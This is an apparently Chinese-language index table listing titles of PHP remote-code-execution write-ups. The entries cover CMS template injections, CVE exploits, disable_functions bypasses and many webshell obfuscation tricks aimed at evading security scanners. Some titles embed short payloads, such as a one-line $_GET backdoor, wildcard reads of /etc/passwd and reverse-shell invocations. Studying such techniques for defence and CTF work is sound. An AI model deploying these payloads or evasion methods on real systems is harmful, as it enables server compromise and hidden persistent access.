| [ModSecurity OWASP CRS 3.0 paranoia level 下的 RCE 拦截差异：PL1/PL2 靠 930120 与 920270-920272 字符范围、通配符可过；PL3 重复 ? 触发元字符异常，用 3 个 ? 的 /?in/cat /et?/passw? 绕过；PL4 字符集收窄到字母数字与 &,-.:=_ 基本无解](web-php-rce-owasp-crs-paranoia-level-rce-payload-bypass-pl3-minimal-wildcard.md) | verified | medium | 2026-12-20 |
| [Moodle TinyMCE 拼写检查器 aspell 路径注入：管理员把 Path to aspell 改成 shell 命令，触发拼写检查即执行](web-php-rce-moodle-tinymce-spellchecker-aspell-path-rce.md) | verified | high | 2026-11-12 |
| [MuYuCMS 后台 editor save_file：file_key 只是 md5(路径+mtime) 可预测，配 create_node 空文件实现任意位置写 WebShell](web-php-rce-muyucms-editor-save-file-file-key-write.md) | verified | high | 2026-11-16 |
| [mysql -e 拼接注入且 select/分号/换行被过滤：在已闭合语句后用 UPDATE + REGEXP 前缀比较 + IF(SLEEP) 做时间盲注](web-php-rce-mysql-e-injection-update-regexp-time-blind.md) | verified | high | 2026-12-13 |
| [MyWebSQL 管理后台默认口令 admin/admin 登录后利用 CVE-2019-7731 认证后 GetShell](web-php-rce-mywebsql-default-admin-cve-2019-7731-getshell.md) | verified | low | 2026-12-16 |
| [nbnbk 商城 download_img：url 交 curl_exec、path 交 fopen(...,"a") 直写，凭 wx_login token 把远程 PHP 落到 Web 目录 getshell](web-php-rce-nbnbk-download-img-curl-fopen-webshell.md) | verified | high | 2026-11-16 |
| [Nginx rewrite 图片后缀伪装的 PHP webshell：访问 .png 内部改写为 .php 执行，访问日志只见图片请求以逃避日志审查](web-php-rce-nginx-rewrite-image-suffix-webshell-log-evasion.md) | verified | high | 2026-12-21 |
| [NZCMS 后台微信支付配置写 wx_config.php：webname 未 addslashes 直接进单引号常量，闭合写入 phpinfo/webshell](web-php-rce-nzcms-wxpay-config-const-injection-webshell.md) | verified | high | 2026-11-20 |
| [OpenSNS 前台 doSendShare 的 POST query 经 parse_str 进 ShareModel::getInfo 的 D(app/model)->method(id) 动态分派：调 Home/FileModel::upload 走 ThinkPHP Upload 默认配置（空 mimes/exts）上传任意后缀 webshell，再用 ucenter uid 注入读 ocenter_file 取回路径](web-php-rce-opensns-dosendshare-post-query-parse-str-filemodel-upload-webshell.md) | verified | high | 2026-12-22 |
| [OpenSNS 前台 shareBox 的 query 变量覆盖到任意模型 public 方法调用，Schedule runSchedule 经 _validationFieldItem 用 assert 执行任意代码](web-php-rce-opensns-sharebox-query-varcov-arbitrary-model-method-assert.md) | verified | high | 2026-11-17 |
| [OurPHPCMS 后台在线模板编辑 `{system('whoami')}` 标签代码执行：ourphp_filebox.php 改模板 + 前台渲染触发 getshell](web-php-rce-ourphpcms-template-editor-system-tag.md) | verified | medium | 2026-11-14 |
| [Pandora FMS netflow 视图 ip_src 命令注入：闭合引号后 curl 带外确认执行（CVE-2019-20224）](web-php-rce-pandorafms-netflow-ip-src-command-injection.md) | verified | medium | 2026-11-08 |
| [PbootCMS 2.0.9 后台站点信息 pboot:if 模板注入：函数名插 \x01 绕过检查，call_user_func/getallheaders 从请求头取 assert 回调与代码执行](web-php-rce-pbootcms-v209-siteinfo-iflabel-getallheaders-assert-callback.md) | verified | high | 2026-11-22 |
| [PbootCMS 3.0.4 前台 keyword 模板注入 RCE：{pboot{user:password}:if 双写还原 + 点号拼接函数名绕过三重正则](web-php-rce-pbootcms-keyword-iflabel-memberlabel-doublewrite-bypass.md) | verified | high | 2026-11-18 |
| [PbootCMS pboot:if 模板注入：include/array 语言结构绕过 function_exists，裸常量与 __FILE__/PAGE 常量无引号拼图片马路径 getshell](web-php-rce-pbootcms-iflabel-include-language-construct-constant-path.md) | verified | high | 2026-12-13 |
| [PbootCMS pboot:if 表达式注入配合三元字符串拼接函数名绕过 WAF 与 RASP](web-php-rce-pbootcms-iflabel-dynamic-function-waf-rasp-bypass.md) | verified | high | 2026-11-05 |
| [PbootCMS v1.2.1 前台 pboot:if 模板注入：eval 语言结构绕过 function_exists 检查，keyword 参数/留言板触发任意 PHP 代码执行](web-php-rce-pbootcms-v121-frontend-eval-language-construct-iflabel.md) | verified | high | 2026-12-19 |
| [PbootCMS V3.0.1 后台站点信息模板注入：`pboot\:if` 反斜杠绕过 pboot:if→pboot@if 替换，控制字符 + array_filter/session_id 回调执行 system](web-php-rce-pbootcms-v301-backend-siteinfo-iflabel-backslash-arrayfilter-session-callback.md) | verified | high | 2026-11-20 |
| [PbootCMS 前台 URL 反射进 Spider 脚本并写入 HTML 缓存，二次命中解释执行 PHP](web-php-rce-pbootcms-html-cache-poisoning-rce.md) | verified | high | 2026-11-05 |
| [PbootCMS 后台升级功能任意文件读取：list 参数进 SQL 执行分支，报错回显文件内容（Windows 路径穿越）](web-php-rce-pbootcms-upgrade-controller-sql-error-file-read.md) | verified | medium | 2026-12-13 |
| [PbootCMS 后台站点信息插入 PHP + 动态缓存触发 copy() 落地 WebShell](web-php-rce-pbootcms-backend-siteinfo-copy-webshell.md) | verified | high | 2026-11-05 |
| [PbootCMS 后台统计代码字段 HTML 实体经 decode_string 解码写入模板编译缓存执行 PHP](web-php-rce-pbootcms-siteinfo-statistical-decode-string-compile-cache.md) | verified | medium | 2026-12-10 |
| [PbootCMS 备份 config.tar.gz 泄露 → SQLite 拖库破解后台口令 → 模板标签动态函数拼写 RCE](web-php-rce-pbootcms-backup-sqlite-admin-template-rce.md) | verified | high | 2026-11-16 |
| [PbootCMS 留言板存储型模板注入：pboot:if 双写绕过 str_replace + 控制字符绕过 eval 安全检查写 WebShell（CVE-2020-23580）](web-php-rce-pbootcms-message-iflabel-doublewrite-eval-checks-bypass.md) | verified | medium | 2026-11-15 |
| [Pdo\Sqlite::loadExtension 加载恶意扩展库实现 RCE（PHP 8.4+）](web-php-rce-pdo-sqlite-loadextension.md) | verified | high | 2026-11-05 |
| [pfSense pfBlockerNG index.php Host 头命令注入写 passthru webshell（CVE-2022-31814）：单引号闭合 + base64|php 落盘，find/cat 取 flag](web-php-rce-pfsense-pfblockerng-host-header-command-injection-webshell.md) | verified | high | 2026-12-10 |
| [PHP 5.2 魔术引号环境写 WebShell：写入内容被自动转义时用 stripslashes($_POST[...]) 让蚁剑连通](web-php-rce-magic-quotes-stripslashes-webshell-write-bypass.md) | verified | medium | 2026-11-07 |
| [PHP 7.0-7.4.3 debug_backtrace UAF 绕过 disable_functions（蚁剑插件）](web-php-rce-php7-backtrace-uaf-disable-functions-bypass.md) | verified | medium | 2026-11-05 |
| [PHP 7.4 opcache.preload + FFI 绕过 disable_functions：借 preload 文件里 Serializable 类 gadget 调用 FFI::cdef 声明进程内 php_exec C 函数执行命令](web-php-rce-disable-functions-ffi-preload-gadget-php-exec.md) | verified | high | 2026-12-16 |
| [PHP 7.4 opcache.preload + Serializable 类可变函数调用绕过 FFI 限制：unserialize 触发 $this->data['func']($this->data['arg']) 在预加载文件调用帧内执行 FFI::cdef，导入 system 绕 disable_functions](web-php-nextphp-preload-serializable-variable-function-ffi-cdef-system.md) | verified | high | 2026-12-16 |
| [PHP 7.4+ FFI 绕过 disable_functions：FFI::cdef 声明 system 并直接调用 C 函数](web-php-rce-disable-functions-ffi-cdef-system.md) | verified | high | 2026-11-17 |
| [PHP 8 UAF 内存破坏解析 zif_system 绕过 disable_functions](web-php-rce-uaf-memory-corruption-disable-functions-bypass.md) | verified | high | 2026-11-05 |
| [PHP 8.1.0-dev 后门：User-Agentt 头 zerodiumsystem() 包裹系统命令直接执行并回显](web-php-rce-php-810-dev-user-agentt-zerodiumsystem-backdoor.md) | verified | high | 2026-11-16 |
| [PHP < 7.1.9 用不可见字符（0x7F）作变量名绕过「$变量(...)」正则查杀](web-php-rce-webshell-invisible-char-variable-name-regex-bypass.md) | verified | medium | 2026-11-12 |
| [PHP AJAX 调度端点用户可控 __class/__function/__args：去掉 __class 参数回落到任意全局函数，phpinfo 探测后用 exec+__args 执行命令](web-php-rce-ajax-class-function-args-dynamic-dispatch-any-function.md) | verified | high | 2026-12-17 |
| [PHP assert 一句话的请求级 WAF 绕过：函数名拆分拼接 + 嵌套 call_user_func + base64 代码，自定义回调函数名消除 eval/assert 流量特征](web-php-rce-assert-oneshell-request-waf-callback-base64-bypass.md) | verified | medium | 2026-12-14 |
| [PHP concat 数组触发 error_handler 释放数组的 UAF（bug #81705）：伪造 zend_closure 调 zif_system 绕过 disable_functions](web-php-rce-concat-array-error-handler-uaf-fake-closure-zif-system.md) | verified | medium | 2026-11-15 |
| [PHP copy() 目的文件名由 user_id/extension 未过滤拼接：/../../ 穿越写任意 PHP 文件 getshell](web-php-copy-destination-userid-extension-traversal-write.md) | verified | medium | 2026-12-14 |
| [PHP create_function 匿名函数在函数表里的运行时名字是 \x00lambda_%d（进程内递增）：当回调名可由用户输入指定时用 %00lambda_1 调用它——需靠并发请求逼 Apache prefork 开全新 PHP 进程让计数从 1 开始](web-php-rce-create-function-lambda-name-fresh-process-prefork.md) | verified | medium | 2026-12-21 |
| [PHP create_function 回调点代码注入：} 闭合函数体并用八进制转义绕过黑名单](web-php-rce-create-function-callback-gadget.md) | verified | high | 2026-11-05 |
| [PHP disable_functions 下用 LD_PRELOAD 劫持子进程执行命令](web-php-rce-disable-functions-ld-preload.md) | verified | medium | 2026-11-05 |
| [PHP disable_functions 绕过：error_log(msg, 1) 拉起 /bin/sh 子进程加载 putenv(LD_PRELOAD) 恶意库——sendmail 未安装也可用 constructor 或劫持 getuid](web-php-rce-disable-functions-errorlog-sh-shared-lib-constructor.md) | verified | high | 2026-12-17 |
| [PHP disable_functions 绕过：Imagick 处理 EPT 触发 Ghostscript 子进程，putenv(LD_PRELOAD) 劫持 gs 的 fflush（policy.xml 禁 PS/PDF/EPI/XPS 时 EPT 仍可用）](web-php-rce-disable-functions-imagick-ept-ghostscript-ldpreload-fflush.md) | verified | high | 2026-12-17 |
| [PHP disable_functions 绕过：Imagick 将 bmp 转 wdp 时 delegate 调 /bin/mv 起子进程，putenv(LD_PRELOAD) 加载恶意 .so 执行命令](web-php-rce-disable-functions-imagick-bmp-wdp-mv-delegate-ldpreload.md) | verified | high | 2026-12-17 |
| [PHP disable_functions 绕过：mcrypt_module_open 指定目录经 libltdl 动态加载自定义加密算法 .la/.so，native 代码直接调 libc system 执行命令](web-php-rce-disable-functions-mcrypt-module-open-shared-lib.md) | verified | medium | 2026-12-22 |
| [PHP disable_functions 绕过：pcntl_exec 在当前进程空间用 execve 执行指定程序，pcntl_exec('/usr/bin/python', ['-c', '…socket 反弹 shell…']) 直接拉起 python 反弹 shell（需 pcntl 扩展，PHP 4.2+）](web-php-rce-disable-functions-pcntl-exec-python-reverse-shell.md) | verified | medium | 2026-12-15 |
| [PHP disable_functions 绕过：putenv 覆盖 PATH 后 Imagick 处理 EPT 按 PATH 找到同名恶意程序 gs，取代 Ghostscript 执行命令](web-php-rce-disable-functions-imagick-ept-putenv-path-gs-hijack.md) | verified | high | 2026-12-17 |
| [PHP disable_functions 绕过：putenv(MAGICK_CONFIGURE_PATH) 指向自定义 delegates.xml，把 EPT(ps:alpha) delegate 的 command 换成任意命令](web-php-rce-disable-functions-imagick-magick-configure-path-delegates-rce.md) | verified | high | 2026-12-17 |
| [PHP disable_functions 绕过：任意文件上传把 gconv-modules 与恶意 .so 放进可写目录，putenv 设 GCONV_PATH 后调用 iconv 触发 gconv_init 执行](web-php-rce-iconv-gconv-path-disable-functions-bypass.md) | verified | medium | 2026-11-16 |
| [PHP disable_functions 绕过：漏禁 pcntl 时 pcntl_fork 子进程 pcntl_exec 执行落盘 bash 脚本，重定向输出文件后读回命令回显](web-php-rce-disable-functions-pcntl-fork-exec-script-file-output.md) | verified | medium | 2026-12-21 |
| [PHP escapeshellarg 结果再被双引号包裹即失效：双引号内反引号/$() 仍做命令替换，Codiad filemanager 搜索参数的 shell_exec 拼接可远程执行命令并 wget 脚本反弹 shell](web-php-rce-escapeshellarg-wrapped-in-double-quotes-backtick-command-injection.md) | verified | high | 2026-12-22 |
| [PHP escapeshellarg()+escapeshellcmd() 连用引号破坏：URL 注入单引号让 escapeshellcmd 二次转义反斜杠，把 -F file=@flag.php -x 代理 变成 curl 独立选项外带文件](web-php-rce-escapeshellarg-escapeshellcmd-quote-break-curl-option-injection.md) | verified | medium | 2026-12-20 |
| [PHP eval 一句话绕过 D盾：eval($b=&$a) 引用赋值与 eval(/**/($a)) 注释+括号插入语法混淆（已知后门插 /**/ 从 5 级变 0 级）](web-php-rce-webshell-eval-reference-comment-paren-dshield-evasion.md) | verified | medium | 2026-12-17 |
| [PHP eval 下用函数链定位与读取 flag：localeconv+scandir 列目录、array_rand/next 选取、include/require 读文件](web-php-rce-eval-function-chain-flag-selection.md) | verified | high | 2026-11-16 |
| [PHP eval 中把 session_id() 当命令或文件名：PHPSESSID Cookie 值受控导致命令执行与文件读取](web-php-rce-session-id-content-command.md) | verified | medium | 2026-11-16 |
| [PHP eval 双引号拼接 + addslashes + 正则禁 [A-Za-z0-9]+\( 绕过：双引号 ${...} 复杂语法在字符串内执行函数，payload ${(system)(id)} 无引号无连续字母+括号 RCE](web-php-rce-eval-complex-variable-syntax-addslashes-regex-bypass.md) | verified | high | 2026-12-16 |
| [PHP eval 后读 /proc/self/maps + /proc/self/mem：从进程内存恢复已被清空文件中的隐藏变量](web-php-rce-proc-self-maps-mem-recover-variable.md) | verified | high | 2026-11-16 |
| [PHP eval 字符黑名单 jail 的文件读取原语：glob 通配绕文件名、双 hex2bin 与 md5 原始字节构造被禁字符、getenv/__FILE__ 无引号拼串、finfo 构造报错泄文件内容](web-php-rce-eval-jail-char-blacklist-file-read-primitives.md) | verified | high | 2026-12-13 |
| [PHP eval 标识符白名单 + 80 字符限制绕过：用 base_convert/dechex 运行时算出 hex2bin 与 _GET，借 {} 裸词下标（白名单名 pi/abs）与变量变量从 GET 参数取函数名和参数](web-php-rce-eval-whitelist-length-base-convert-hex2bin-get-bridge.md) | verified | high | 2026-12-16 |
| [PHP eval 标识符白名单绕过：白名单混入变量名，在允许函数参数中赋值，借 0=="flag" 弱比较通过](web-php-rce-eval-identifier-whitelist-assignment-flag-compare.md) | verified | high | 2026-12-13 |
| [PHP eval 校验副本不校验原串：getallheaders() 把请求头变成任意函数参数，system(implode(...)) 命令执行](web-php-rce-eval-getallheaders-no-param-function-call.md) | verified | high | 2026-11-05 |
| [PHP exec 4 字符命令长度限制绕过：> 重定向拼文件 + sh 执行](web-php-rce-four-char-command-length-bypass.md) | verified | high | 2026-11-06 |
| [PHP FFI 加载上传的 ELF 共享库：FFI::cdef 以可控路径 dlopen，ELF constructor 在加载时直接执行命令](web-php-rce-ffi-cdef-uploaded-shared-library-constructor.md) | verified | high | 2026-12-14 |
| [PHP ftp:// 包装器 PASV 降级投递 FastCGI：file_put_contents 把 payload 打进本机 php-fpm，PHP_ADMIN_VALUE 加载恶意 .so 绕 disable_functions](web-php-rce-ftp-wrapper-pasv-fastcgi-extension-bypass.md) | verified | high | 2026-11-17 |
| [PHP iconv 触发 glibc ISO-2022-CN-EXT 堆溢出（CVE-2024-2961）：php://filter 堆风水劫持 Zend MM free_slot 调用 system](web-php-rce-glibc-iconv-iso2022cn-ext-heap-overflow-cve-2024-2961.md) | verified | medium | 2026-12-13 |
| [PHP imap_open CVE-2018-19518：mailbox 参数注入 ssh -oProxyCommand 命令执行（Debian/Ubuntu 的 rsh 实为 ssh）](web-php-rce-imap-open-proxycommand-cve-2018-19518.md) | verified | high | 2026-12-17 |
| [PHP mail() 第五参数未过滤透传 sendmail 选项实现任意文件读取：-C 把目标文件当配置文件加载，-X 把 unknown configuration line 解析报错连同文件行内容写入日志，读日志即得源码；同注入 -X 写 web 目录即 webshell](web-php-rce-mail-fifth-param-sendmail-c-config-x-log-file-read.md) | verified | high | 2026-12-20 |
| [PHP mail() 第五参数注入 sendmail -C 加载上传的 sendmail.cf：把 Mlocal 邮件程序改成 /usr/bin/php，让邮件正文被 PHP 解析执行](web-php-rce-sendmail-cf-upload-mlocal-php-mailer-code-exec.md) | verified | medium | 2026-12-22 |
| [PHP mail() 第五参数注入：FILTER_VALIDATE_EMAIL 引号重叠绕过 + escapeshellarg/escapeshellcmd 二次转义，注入 sendmail -X 把含 PHP 代码的日志写进 web 目录](web-php-rce-mail-additional-parameters-sendmail-x-log-webshell.md) | verified | medium | 2026-12-13 |
| [PHP OOM 清理路径堆破坏：恶意 multipart 请求触发未认证 RCE](web-php-rce-php2shell-oom-multipart.md) | verified | medium | 2026-11-04 |
| [PHP ping 命令注入：IP 校验正则缺少 $ 结尾锚点，0.0.0.0;命令 直接拼进 exec，DNSLog 取回显](web-php-rce-ping-regex-no-end-anchor-semicolon-dnslog.md) | verified | high | 2026-12-20 |
| [PHP ping 命令注入：只过滤斜杠时用分号注入并写入 WebShell](web-php-rce-ping-slash-filter-semicolon-webshell-write.md) | verified | high | 2026-11-08 |
| [PHP preg_match 单行黑名单的换行绕过：JSON 里放原始换行让 ^.*黑名单.*$ 失配放行，再用绝对路径 /bin/cat 绕过 PATH=jail](web-php-rce-preg-match-newline-singleline-blacklist-json-path-jail.md) | verified | high | 2026-12-15 |
| [PHP putenv 注入 BASH_FUNC_ 导出函数执行命令](web-php-rce-putenv-bash-func-env-injection.md) | verified | high | 2026-11-05 |
| [PHP putenv(LD_PRELOAD) 借 ImageMagick 处理 wmv 调起的 ffmpeg 子进程加载恶意 .so：MSL 8BIM 写入 + 任意对象实例化触发](web-php-rce-imagick-wmv-ffmpeg-delegate-ldpreload.md) | verified | high | 2026-12-13 |
| [PHP ReflectionClass::newInstanceArgs 任意类实例化：SimpleXMLElement 读文件 + Imagick MSL gray: 写 webshell](web-php-reflectionclass-newinstanceargs-imagick-msl-webshell.md) | verified | medium | 2026-11-06 |
| [PHP shell_exec webshell 只回显 STDOUT：命令尾部加 2>/dev/stdout 把报错并入响应便于盲调试，漏加则 STDERR 落 Web 错误日志成为痕迹](web-php-rce-webshell-shell-exec-stderr-dev-stdout-visible.md) | verified | medium | 2026-12-21 |
| [PHP shell_exec 黑名单绕过：c''at 引号拼接 + /f* 通配符读取 flag](web-php-rce-shell-exec-quote-concat-glob-flag.md) | verified | high | 2026-11-06 |
| [PHP Shellshock（CVE-2014-6271）绕过 disable_functions：putenv 注入函数体 + error_log 触发 bash](web-php-rce-disable-functions-shellshock-putenv-errorlog.md) | verified | high | 2026-11-17 |
| [PHP SplDoublyLinkedList unset UAF（bug #80111）：任意地址读 + 伪造 closure 的 handler 指向 zif_system 绕过 disable_functions](web-php-rce-spldoublylinkedlist-unset-uaf-fake-closure-system.md) | verified | medium | 2026-11-20 |
| [PHP system() 拼接 mysql -e 的客户端命令注入：换行逃出 SQL 注释后以 system/DELIMITER 执行命令与读表](web-php-rce-mysql-client-command-newline-breakout.md) | verified | high | 2026-12-13 |
| [PHP WebShell RSA 加密流量编码器（蚁剑 myencoder）](web-php-rce-webshell-rsa-traffic-encoder.md) | verified | high | 2026-11-05 |
| [PHP WebShell 业务数据载体分片重组：10 种数组/配置/流/迭代器隐写绕过 AI 检测](web-php-rce-webshell-business-data-carrier-obfuscation.md) | verified | medium | 2026-11-06 |
| [PHP WebShell 免杀生成器：Referer 子域动态干扰字符 + 分片字符串 + create_function/$GLOBALS 间接调用，过安全狗/D盾/OpenRASP](web-php-rce-webshell-referer-interference-create-function-globals-evasion.md) | verified | high | 2026-11-15 |
| [PHP WebShell 免杀：array_map 回调改传「类名::方法名」字符串 x::f，在类方法内完成 $b($a) 变量函数调用，静态查杀零检出](web-php-rce-webshell-array-map-class-callable-evasion.md) | verified | medium | 2026-12-18 |
| [PHP WebShell 免杀：eval 参数经 base64 往返 + mb_convert_encoding 编码转换中转，打断主机防护对「外部可控」的判定](web-php-rce-webshell-mb-convert-encoding-eval-taint-evasion.md) | verified | medium | 2026-12-22 |
| [PHP Webshell 免杀：eval/assert 参数用注释与冗余代码填充、substr 截断中断拼接推断、常量串加函数传参（PHP5）绕过 D盾](web-php-rce-webshell-eval-assert-argument-padding-substr-evasion.md) | verified | medium | 2026-11-16 |
| [PHP WebShell 免杀：str_rot13 运行时还原 assert + explode 分隔拆分 + 函数/类双层封装过 D盾](web-php-rce-webshell-strrot13-explode-class-assert-evasion.md) | verified | medium | 2026-11-18 |
| [PHP WebShell 免杀：函数名藏进 XML（DOMDocument/DOMXPath、XMLReader、SimpleXMLElement）解析后以变量函数调用 system](web-php-rce-webshell-xml-parser-dynamic-call-av-bypass.md) | verified | high | 2026-12-10 |
| [PHP WebShell 免杀：利用变量追踪只看初始常量——先 $b = 'echo "111"' 再用 $b = c() 的函数返回值覆盖，eval($b) 被判定 0 检出](web-php-rce-webshell-variable-tracking-initial-constant-eval-evasion.md) | verified | medium | 2026-12-18 |
| [PHP WebShell 免杀：字符串按位取反 + 可变变量 + array_map 动态调用](web-php-rce-webshell-string-not-dynamic-call-av-bypass.md) | verified | high | 2026-11-05 |
| [PHP WebShell 免杀：对已知后门做等价小改（$_REQUEST 换 $_GET、变量/参数改名）降低相似度，绕过样本库/相似度查杀](web-php-rce-webshell-similarity-sample-mutation-evasion.md) | verified | medium | 2026-12-18 |
| [PHP WebShell 免杀：把 /e 模式的 preg_replace 写成数组形式 preg_replace(array("/.*/e"), $_REQUEST["a"], "") 绕过静态查杀](web-php-rce-webshell-preg-replace-array-e-modifier-evasion.md) | verified | medium | 2026-12-18 |
| [PHP Webshell 免杀：把 assert/eval 与变量函数调用藏进类/魔术方法/try-catch-finally/循环的多层嵌套，使 D盾静态规则漏报](web-php-rce-webshell-nested-block-magical-method-dshield-evasion.md) | verified | medium | 2026-11-16 |
| [PHP WebShell 免杀：把危险函数名拆成字符数组（array('a','s','s','e','r','t')）在 for 循环里逐元素拼接成变量函数再调用，绕过静态查杀（含 include($_FILES tmp_name) 与 set_error_handler 变体）](web-php-rce-webshell-array-char-concat-function-name-bypass.md) | verified | medium | 2026-12-22 |
| [PHP WebShell 免杀：把变量函数调用塞进数组元素（$b=[''=>$a($_POST['q'])] 与多维数组 array(array('a'=>...))）破坏敏感调用结构匹配](web-php-rce-webshell-array-element-wrapper-call-assert-evasion.md) | verified | low | 2026-12-16 |
| [PHP WebShell 免杀：正则拦截「$变量(...)」调用形态时，改用 call_user_func_array 回调包装绕过](web-php-rce-webshell-callback-wrapper-variable-function-regex-bypass.md) | verified | medium | 2026-11-12 |
| [PHP WebShell 免杀：自定义编码（Base32 换表/ROT13/二进制/ASCII 移位）+ eval 绕过编码函数查杀规则](web-php-rce-webshell-custom-encoding-eval-scanner-bypass.md) | verified | high | 2026-11-17 |
| [PHP WebShell 免杀：请求参数经 substr/mb_substr 切成首字符与剩余段，再 eval($a.$b) 拼回执行，打断 D盾对 eval(用户输入) 的特征追踪](web-php-rce-webshell-substr-split-concat-eval-dshield-evasion.md) | verified | medium | 2026-12-16 |
| [PHP WebShell 免杀：请求后传自定义编码载荷——explode('|', base64_decode($x)) 解出函数名与参数再 call_user_func 分发，马体无敏感词](web-php-rce-webshell-post-delivered-encoded-callable-payload.md) | verified | medium | 2026-12-16 |
| [PHP WebShell 免杀：运行时从远程 HTTP 获取 payload 或解码参数，绕过沙盒/动态查杀](web-php-rce-webshell-remote-http-payload-sandbox-evasion.md) | verified | high | 2026-11-17 |
| [PHP WebShell 免杀：重写内置函数绕 webdir+ 函数名规则，再用类魔术方法与无关函数噪声骗过 D盾](web-php-rce-webshell-function-rewrite-junk-noise-dshield-evasion.md) | verified | high | 2026-11-17 |
| [PHP WebShell 免杀：静态查杀把回调函数本身列入黑名单时，用命名空间前缀、&& 链、函数封装、运行时编码、三元表达式与垂直制表符+trim 绕过 D盾](web-php-rce-webshell-callback-blacklist-syntax-evasion-dshield.md) | verified | medium | 2026-12-14 |
| [PHP WebShell 多层免杀：函数名分片重建 + 冷门回调 sink + goto/自定义函数拆分控制流绕过静态正则](web-php-rce-webshell-name-rebuild-callback-goto-multilayer.md) | verified | medium | 2026-11-08 |
| [PHP WebShell 环境差异免杀：从 $_SERVER 排序、QUERY_STRING、$GLOBALS、内建函数索引取外部值让检测环境求值不同](web-php-rce-webshell-environment-differential-evasion.md) | verified | medium | 2026-11-16 |
| [PHP WebShell 绕过模拟污点引擎：包含自分片 + fatal error 容错差异，借 register_shutdown_function 执行](web-php-rce-webshell-simulated-taint-controlflow-fatal-shutdown.md) | verified | medium | 2026-12-10 |
| [PHP WebShell 绕过模拟污点引擎：引擎不建模文件写入，先写后含拼出完整后门](web-php-rce-webshell-simulated-taint-write-then-include.md) | verified | medium | 2026-12-10 |
| [PHP WebShell 绕过模拟污点引擎：解析器版本/多字节编码/ini_set 求值差异让引擎算出安全常量](web-php-rce-webshell-simulated-taint-eval-differential.md) | verified | medium | 2026-12-10 |
| [PHP XOR 混淆 Webshell 的动态参数名：本地还原 $_GET/_POST 与回调名，用 mt_rand 乘积（约 300 种）作 POST 变量名执行命令](web-php-rce-webshell-xor-random-product-param-name.md) | verified | high | 2026-11-12 |
| [PHP 一句话木马 eval/assert 可变函数调用限制：eval 为语言构造器不可变调用，assert 自 7.1 起禁止字符串参数动态断言，按 PHP 版本改写马体](web-php-rce-webshell-eval-assert-variable-function-version.md) | verified | high | 2026-12-14 |
| [PHP 一句话木马免杀：@eval(end($_GET)) 取最后一个 GET 参数执行](web-php-rce-webshell-end-get-last-param-eval.md) | verified | medium | 2026-11-06 |
| [PHP 上传内容 WAF 绕过：chr() 拼接 system 与命令的 ASCII 马](web-php-rce-upload-chr-ascii-webshell-waf-bypass.md) | verified | medium | 2026-11-06 |
| [PHP 任意 putenv + 固定文件名写文件：LD_PRELOAD 劫持 system(wget) 子进程 RCE 与 SUID nl 读取](web-php-rce-putenv-fixed-filename-write-ldpreload-wget.md) | verified | high | 2026-11-07 |
| [PHP 免杀 Webshell 多条件环境门控：UA/沙箱特征/杀软进程/时间窗全部满足才执行载荷，分析环境只看到 Access denied](web-php-rce-php-webshell-multi-condition-environment-gating.md) | verified | medium | 2026-12-10 |
| [PHP 免杀 WebShell：array_column+implode 拼装 system 与 _SERVER、变量变量取 Accept 头、extract+array_map 回调执行，恒假分支与随机元素作诱饵](web-php-rce-array-column-implode-extract-array-map-webshell-bypass.md) | verified | medium | 2026-12-13 |
| [PHP 免杀 webshell：filter_input 配 FILTER_CALLBACK 由 PHP 隐式调用自定义回调执行命令](web-php-rce-filter-input-filter-callback-webshell.md) | verified | high | 2026-12-10 |
| [PHP 免杀 webshell：get_meta_tags 从 HTML meta 标签取函数名与参数并动态调用](web-php-rce-get-meta-tags-meta-tag-function-call.md) | verified | high | 2026-12-10 |
| [PHP 免杀 WebShell：反射 newInstance / __invoke / trait / 静态调用非静态方法 包装可变函数调用 + 可变变量取参](web-php-rce-webshell-oop-wrapper-reflection-trait-evasion.md) | verified | medium | 2026-11-18 |
| [PHP 免杀 WebShell：类封装 + array_map(assert, $_POST) 回调执行](web-php-rce-class-array-map-assert-webshell.md) | verified | medium | 2026-11-08 |
| [PHP 免杀文件读写原语矩阵：用 highlight_file/ZipArchive/XMLWriter/SplFileInfo 等非常见类与函数替代 file_get_contents/fopen，绕过检测引擎函数黑名单](web-php-rce-uncommon-file-io-api-detection-evasion.md) | verified | medium | 2026-11-14 |
| [PHP 免杀马本地加解密往返套壳：AES-256-CBC 高低半字节拆分 / XOR+serialize 无意义变换 + ${"_PO"."ST"} 变量名拼接后 system 执行](web-php-rce-webshell-local-crypt-roundtrip-system-evasion.md) | verified | medium | 2026-12-10 |
| [PHP 免杀：用 iconv_mime_decode 解码 MIME 编码字运行时还原 fopen/fread/file/filesize 函数名，源码不出现敏感函数字面量](web-php-rce-iconv-mime-decode-function-name-obfuscation.md) | verified | medium | 2026-11-14 |
| [PHP 全局变量覆盖 + if/elseif 缺 else：请求参数直达 popen 的命令执行审计技巧](web-php-rce-globals-overwrite-missing-else-popen.md) | verified | medium | 2026-11-09 |
| [PHP 写马脚本分析：口令参数 GET[1]=GET.fPZ87 命中后向 t.php 追加一句话，函数名由请求参数经 str_replace(vey→ert、ilo→ass) 变形（ilovey→assert）再以 $_POST[1] 为代码执行](web-php-rce-webshell-writer-str-replace-func-name-backdoor.md) | verified | high | 2026-12-20 |
| [PHP 函数名前置反斜杠绕过 in_array 精确黑名单，call_user_func 任意命令执行](web-php-rce-call-user-func-leading-backslash-blacklist-bypass.md) | verified | high | 2026-11-08 |
| [PHP 加密 WebShell 免杀与伪造云 WAF 拦截页伪装：AES-128-ECB 加密 eval 载荷 + 类/变量函数间接调用，无参访问返回阿里云 WAF 405 页](web-php-rce-php-webshell-aes-ecb-fake-waf-page-disguise.md) | verified | high | 2026-12-10 |
| [PHP 双引号字符串复杂语法注入：{$_GET{x}} 插值取参、${eval($b)} 在字符串求值阶段执行表达式（无需闭合引号）](web-php-rce-double-quoted-complex-syntax-interpolation-eval-injection.md) | verified | high | 2026-12-15 |
| [PHP 反射类常量载体免杀 WebShell：getConstant/getConstants 拼装 assert 函数名 + 可变变量取参](web-php-rce-webshell-reflection-class-constant-function-name-evasion.md) | verified | medium | 2026-11-18 |
| [PHP 反序列化型免杀 WebShell：POST 值拼进 O: 序列化串经 unserialize 触发 __destruct 内 @eval，静态查杀 0 检出](web-php-rce-deserialization-destruct-eval-evasion-webshell.md) | verified | high | 2026-12-21 |
| [PHP 变量函数名异或编码：随机 key 逐字符 XOR 生成「$a.$b.$c」拼接式，静态无完整敏感词](web-php-rce-webshell-xor-encoded-function-name.md) | verified | high | 2026-11-08 |
| [PHP 变量函数后门 `<?php @${_GET}[_GET](${_GET}[GET_]); ?>`：${_GET} 求值为 $_GET，?_GET=函数名&GET_=实参 调用任意函数](web-php-rce-var-var-get-backdoor-dynamic-function-call.md) | verified | medium | 2026-12-22 |
